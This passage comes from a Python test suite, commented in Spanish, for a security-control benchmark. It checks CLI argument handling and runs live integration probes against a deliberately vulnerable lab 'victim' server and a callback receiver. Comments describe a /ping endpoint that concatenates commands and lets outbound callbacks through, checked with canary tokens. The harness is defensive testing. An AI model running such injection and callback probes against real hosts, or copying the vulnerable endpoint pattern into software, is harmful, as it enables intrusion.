            ("con defecto", BenchmarkSummary(2, 1, 1, 0, 50.0, {}, []), 1),
            ("defecto y error", BenchmarkSummary(3, 1, 1, 1, 50.0, {}, []), 1),
            ("solo errores", BenchmarkSummary(2, 1, 0, 1, 100.0, {}, []), 2),
            ("catálogo roto", BenchmarkSummary(1, 1, 0, 0, 100.0, {}, [], ["x.json: roto"]), 2),
        ]
        for label, summary, expected in cases:
            with self.subTest(label):
                code, _, _, _ = self.run_with_summary(summary)
                self.assertEqual(code, expected)
                code, _, _, _ = self.run_with_summary(summary, ["--exit-zero"])
                self.assertEqual(code, 0)

    def test_quiet_line_shows_na_and_catalog_errors(self):
        summary = BenchmarkSummary(1, 0, 0, 1, None, {}, [], ["x.json: roto"])
        _, out, err, _ = self.run_with_summary(summary)
        self.assertIn("Conformidad: N/A", out)
        self.assertIn("Errores: 1", out)
        self.assertIn("Errores de catálogo: 1", err)

    def test_unknown_case_id_returns_2_without_running(self):
        code, _, err, runner_cls = self.run_with_summary(
            BenchmarkSummary(0, 0, 0, 0, None, {}, []),
            ["--case", "TC-1", "--case", "TC-NO-EXISTE"],
        )
        self.assertEqual(code, 2)
        self.assertIn("TC-NO-EXISTE", err)
        self.assertNotIn("TC-1,", err)
        runner_cls.return_value.run.assert_not_called()

    def test_invalid_oast_args_are_rejected(self):
        for argv in (["--oast-wait", "-1"], ["--oast-interval", "0"]):
            with self.subTest(argv=argv):
                with self.assertRaises(SystemExit) as ctx:
                    self.call_main(argv)
                self.assertEqual(ctx.exception.code, 2)

    def test_configure_console_survives_non_utf8_stdout(self):
        raw = io.BytesIO()
        stream = io.TextIOWrapper(raw, encoding="cp1252")
        with mock.patch.object(sys, "stdout", stream):
            self.cli.configure_console()
            print("\U0001F3AF reporte \u2705")  # no debe lanzar UnicodeEncodeError
            stream.flush()
        self.assertIn(b"reporte", raw.getvalue())

    def test_args_reach_runner_and_json_is_written(self):
        out_path = os.path.join(self.make_tmpdir(), "sub", "dir", "bench.json")
        summary = BenchmarkSummary(0, 0, 0, 0, None, {}, [])
        with mock.patch.object(self.cli, "BenchmarkRunner") as runner_cls:
            runner_cls.return_value.cases = [SimpleNamespace(id="TC-L4-PING-NETWORK-ISOLATION")]
            runner_cls.return_value.run.return_value = summary
            code, out, _ = self.call_main([
                "--url", "http://v:1", "--c2-url", "http://r:2",
                "--callback-url", "http://10.10.10.100:8888",
                "--level", "4", "--case", "TC-L4-PING-NETWORK-ISOLATION",
                "--oast-wait", "6", "--oast-interval", "0.25",
                "--json", out_path, "--quiet",
            ])

        self.assertEqual(code, 0)
        runner_cls.assert_called_once_with(
            base_url="http://v:1", receiver_url="http://r:2",
            catalog_dir=None, callback_url="http://10.10.10.100:8888",
            oast_wait=6.0, oast_interval=0.25,
        )
        runner_cls.return_value.run.assert_called_once_with(
            levels=[4], case_ids=["TC-L4-PING-NETWORK-ISOLATION"],
        )
        self.assertTrue(os.path.isfile(out_path))
        self.assertIn("Conformidad", out)


# ------------------------------------------------------------------------------
# 3. Integración (servicios en vivo; se omite si no están)
# ------------------------------------------------------------------------------

def _is_up(url: str) -> bool:
    try:
        with urllib.request.urlopen(url, timeout=2) as r:
            return r.status == 200
    except Exception:
        return False


class TestBenchmarkIntegrationLive(unittest.TestCase):
    """Pruebas de integración sobre victim_server y receiver en vivo."""

    @classmethod
    def setUpClass(cls):
        cls.victim_up = _is_up(f"{VICTIM_URL}/Login.aspx")
        cls.c2_up = _is_up(f"{RECEIVER_URL}/log")

    def setUp(self):
        if not self.victim_up:
            self.skipTest(f"Servidor víctima no disponible en {VICTIM_URL}")
        self.runner = BenchmarkRunner(
            base_url=VICTIM_URL,
            receiver_url=RECEIVER_URL,
            callback_url=CALLBACK_URL,
        )

    def run_single(self, case_id):
        summary = self.runner.run(case_ids=[case_id])
        self.assertEqual(summary.total_cases, 1, f"Caso {case_id} no encontrado en el catálogo")
        return summary.results[0]

    def test_l1_unauth_users_api_control_effective(self):
        # Tras el endurecimiento L1 (CWE-306): /api/users exige sesión autenticada
        # y nunca divulga el campo password.
        res = self.run_single("TC-L1-UNAUTH-USERS-API")
        self.assertEqual(res.overall_status, STATUS_CONTROL_EFECTIVO, res.summary_evidence)

    def test_l2_sql_error_suppression_control_effective(self):
        # CWE-209 corregido: el servidor ya suprime detalles de BD.
        res = self.run_single("TC-L2-SQL-ERROR-SUPPRESSION")
        self.assertEqual(res.overall_status, STATUS_CONTROL_EFECTIVO, res.summary_evidence)

    def test_l3_l5_cases_are_evaluable(self):
        # No fija si el control está o no corregido: solo que el runner obtiene
        # un veredicto (no ERROR) con todas las sondas ejecutadas.
        for case_id in ("TC-L3-PING-STRICT-IP-VALIDATION",
                        "TC-L3-UPLOAD-EXTENSION-FILTER",
                        "TC-L5-SESSION-STATE-INTEGRITY"):
            with self.subTest(case=case_id):
                res = self.run_single(case_id)
                self.assertIn(res.overall_status, (STATUS_CONTROL_EFECTIVO, STATUS_CONTROL_FALLIDO),
                              res.summary_evidence)
                self.assertGreater(res.attempts_used, 0)

    def test_l4_outbound_isolation_matches_expected_state(self):
        if not self.c2_up:
            self.skipTest(f"Receptor no disponible en {RECEIVER_URL}")
        # Por defecto se espera CONTROL_FALLIDO porque /ping concatena comandos y el
        # callback llega al receptor. Al endurecer /ping: QA_L4_EXPECTED=CONTROL_EFECTIVO.
        res = self.run_single("TC-L4-PING-NETWORK-ISOLATION")
        self.assertEqual(res.overall_status, L4_EXPECTED, res.summary_evidence)
        if L4_EXPECTED == STATUS_CONTROL_FALLIDO:
            failed = [a for a in res.attempts if a.control_status == STATUS_CONTROL_FALLIDO]
            self.assertTrue(failed)
            for a in failed:
                self.assertTrue(re.fullmatch(r"audit_l4_[0-9a-f]{8}", a.canary_token or ""))
                self.assertIn(a.canary_token, a.evidence)


if __name__ == "__main__":
    unittest.main()
